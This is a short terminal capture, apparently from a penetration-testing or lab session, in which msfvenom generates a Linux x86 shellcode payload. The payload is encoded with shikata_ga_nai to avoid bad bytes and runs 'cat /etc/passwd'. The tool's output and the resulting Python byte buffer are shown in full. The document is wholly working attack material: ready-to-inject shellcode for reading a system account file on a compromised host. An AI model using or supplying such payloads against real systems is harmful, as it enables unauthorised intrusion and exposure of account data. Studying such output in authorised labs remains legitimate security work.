└─$ msfvenom -p linux/x86/exec CMD="cat /etc/passwd" -b "\x00\x20" -e x86/shikata_ga_nai -a x86 -f python --platform linux
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 78 (iteration=0)
x86/shikata_ga_nai chosen with final size 78
Payload size: 78 bytes
Final size of python file: 400 bytes
buf =  b""
buf += b"\xda\xc6\xd9\x74\x24\xf4\xbf\x47\x35\xbd\xf1\x58"
buf += b"\x29\xc9\xb1\x0d\x31\x78\x1a\x83\xe8\xfc\x03\x78"
buf += b"\x16\xe2\xb2\x5f\xb6\xa9\xa5\xf2\xae\x21\xf8\x91"
buf += b"\xa7\x55\x6a\x79\xcb\xf1\x6a\xed\x04\x60\x03\x83"
buf += b"\xd3\x87\x81\xb3\xf4\x47\x25\x44\x96\x26\x51\x64"
buf += b"\x77\xcc\xed\x07\xa8\x7e\x6c\xbb\xc5\x09\x0a\x3b"
buf += b"\x7d\xa5\x5b\xda\x4c\xc9"
                                  